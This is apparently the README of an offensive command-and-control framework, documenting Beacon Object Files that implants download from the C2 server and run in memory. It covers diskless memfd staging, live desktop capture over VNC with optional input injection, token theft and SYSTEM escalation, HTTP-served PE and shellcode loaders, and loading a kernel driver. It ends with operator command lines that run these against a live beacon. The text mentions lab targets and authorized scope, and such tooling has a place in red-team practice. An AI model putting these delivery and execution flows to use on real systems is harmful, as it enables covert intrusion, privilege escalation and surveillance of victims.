# bofs/ — Beacon Object File configurations

One YAML file per BOF. Every file is a delivery contract between a BOF and
the lazyaddon beacon client that delivers it (`beacon` for Windows COFF
BOFs, `blacksandbeacon` for Linux ELF BOFs + the in-memory RunELF runtime).

## Schema

| field            | meaning                                                        |
|------------------|----------------------------------------------------------------|
| name             | unique BOF id; matches the filename stem                       |
| description      | one-line capability summary                                    |
| author           | source author                                                  |
| url              | upstream repository                                            |
| source_file      | upstream source path inside `url`                              |
| client           | lazyaddon client that delivers the BOF (`beacon`/`blacksandbeacon`) |
| platform         | `windows` or `linux`                                           |
| category         | `reconnaissance`, `enumeration`, `credential_access`, `persistence`, `execution`, `collection`, `privilege_escalation` |
| client_artifact  | compiled object path relative to the client addon `tool.install_path` |
| required_args    | BOF arguments the beacon command must include                  |
| optional_args    | extra accepted arguments                                       |
| mitre_technique  | MITRE ATT&CK id                                                |
| enabled          | served by the catalog only when true                           |

## Delivery flow

1. `bof_stage <name>` — locate `client_artifact` under the client addon
   install path (`external/.exploit/<client>`) and copy it to
   `sessions/temp_uploads/bofs/<name>`.
2. `bof_run <name> <beacon_client_id> [args...]` — queue
   `bof:https://<lhost>:<c2_port>/download/bofs/<name> <args>` on the C2;
   the live beacon downloads the object over the malleable channel and its
   in-memory loader (`RunELF`) executes it. The loader is native to the
   beacon (BlackSandBeacon), not to the LazyOwn Python shell.
3. Results land in `sessions/<beacon_id>.records.jsonl` (beacon history)
   and `sessions/<ip>/c2/<hash>/beacon.txt`.

## Process model and diskless staging

The LazyOwn side stages and delivers the object; the beacon loads it in
memory. For the diskless stager, `fork()` is the default: the parent exits
so the shell returns and the detached child execveats the beacon from a
`memfd` (nothing touches the target disk). That fork is **deliberate crash
isolation and detachment, not stealth** — the process, memory and network
behaviour stay observable.

To keep the loader in the current process (for debugging or when a detached
child is undesirable), set `BSB_INPROCESS=1`: the stager skips the fork and
execveats in place. Tradeoff: the calling shell is replaced and a loader
crash takes the caller down with it, which is why the fork remains the
default. The native `RunELF` loader that executes the object lives in
BlackSandBeacon, not here; LazyOwn only fetches and stages.

## Related commands

`bof_search`, `bof_info`, `bof_catalog`, `bof_list`, `bof_stage`,
`bof_run`, `bof_install`, `bof_uninstall`, `beacon_deploy`,
`bof_results`, `bof_desktop`. All are orchestratable by `auto_loop` and
`apt_chain` (see `chains/gym_metasploitable_ms2_beacon_bofs.yaml` for the
gym run).

## Desktop pair (`desktop_vnc` / `desktop_vnc_linux`)

Both BOFs ship one source each and share the same three modes, so the
operator watches the desktop of the machine where the beacon runs
(MITRE T1113 screen capture + T1021.005 VNC), read-only by default:

| mode                  | Windows beacon (COFF)                | BlackSandBeacon (ELF)                     |
|-----------------------|--------------------------------------|-------------------------------------------|
| `snap [scale]`        | GDI `BitBlt` + `GetDIBits`           | X11 `XGetImage` (libX11 via `dlopen`)      |
| `serve [port] [view\|full]` | RFB 3.8 server thread (named-event stop) | detached RFB 3.8 server fork (pid-file stop) |
| `stop`                | named event `Local\\LzDesktopVncStop` | SIGTERM to the `/tmp/.lzdskvnc.pid` pid    |

- `snap` downscales (default 50%), converts to 8-bit grayscale, RLE
  compresses and base64-streams one `LZDESKTOP1` block back over the
  beacon channel. The CLI decodes it into
  `sessions/screenshots/<client>_<ts>_<w>x<h>.bmp`.
- `serve` binds the RFB listener on the beacon host (default 5900); any
  VNC client (`vncviewer <rhost>:<port>`) watches the live desktop at
  half resolution. `view` (default) never touches input; `full` adds
  mouse/keyboard injection (documented lab capability).
- Windows beacon plumbing: the `bof:` command now base64-decodes the
  object (C2 `/bof/` wire format) and captures BOF output into the
  encrypted tasking response (1 MiB response buffer).
- Build: `external/.exploit/beacon/bof/desktop_vnc/build.sh` (mingw COFF)
  and `make bof-desktop_vnc` inside the blacksandbeacon checkout (ELF).

Chains: `gym_metasploitable_ms2_desktop_vnc` (Linux, extends the beacon
BOF sweep) and `gym_winbox_desktop_vnc` (Windows, extends the
CompressLoader beacon delivery). Both start with `scope add <target-ip>`
so the whole desktop campaign stays inside the authorized scope.

## probofs suite

`lazyaddons/probofs.yaml` registers the Black Basalt Beacon Object Files
pro suite for the Windows beacon. First use clones
`https://github.com/grisuno/probofs` into `external/.exploit/probofs` and
cross-compiles the COFF objects with `x86_64-w64-mingw32-gcc`:

| Object | Capability | MITRE |
|--------|------------|-------|
| `probofs_getsystem` | Token manipulation, privileged parent duplication, impersonation | T1134 |
| `probofs_sudo` | SYSTEM escalation via impersonation | T1134 |
| `probofs_loader` | HTTP-served encrypted PE reflective loader | T1105 |
| `probofs_loader_fluc` | Module-fluctuation loader | T1105 |
| `probofs_shellcodeloader` | HTTP-served shellcode runner | T1055 |
| `probofs_iat_resolve` | Kernel32 resolution via host IAT walk | T1106 |

`scripts/stage_probofs_bofs.sh` copies the objects into the shared BOF
catalogue.

### Blister kernel driver loader

`bofs/blister_loader.yaml` declares the Windows `blister_loader` BOF
(`external/.exploit/beacon/bof/blister_loader/`). It stages the compiled
Blister kernel driver (`external/.exploit/blister/blister.sys`), decodes the
base64 payload and loads it as service `blister` through `StartServiceA`.
Supported modes are `load`, `status`, `stop` and `unload`.

The Windows beacon loop runs `bof:probofs_sudo` first and queues
`blister:load` only after a matching result record. `modules/blister_support.py`
resolves the reachable C2 relay URL and stages the driver into
`sessions/temp_uploads/bofs/blister.sys`; `blister.sys` is included in
`IMPLANT_STAGE_FILES` for `/s/` after a C2 restart, while the BOF uses the
`/bof/blister.sys` route. Driver loading requires `testsigning` or a signed
driver on Secure Boot guests; otherwise `StartServiceA` reports `577`.
See [`docs/beacon-mutation.md`](../docs/beacon-mutation.md).

Operator flow with a live beacon:

```sh
probofs                                      # stage every probofs object
bof_catalog                                  # confirm registration
bof_run probofs_getsystem <beacon_id> --wait 30
bof_run probofs_iat_resolve <beacon_id> GetTickCount64 --wait 30
bof_run probofs_loader <beacon_id> host:port/cipher.bin/key.bin --wait 40
bof_run probofs_loader_fluc <beacon_id> "host:port/cipher.bin/key.bin 1" --wait 40
bof_run probofs_shellcodeloader <beacon_id> pid/dll/func/host:port/shellcode.bin --wait 60
```

`bof_stage <name>` re-stages one object from the catalogue. Results land
in the beacon record paths described above.
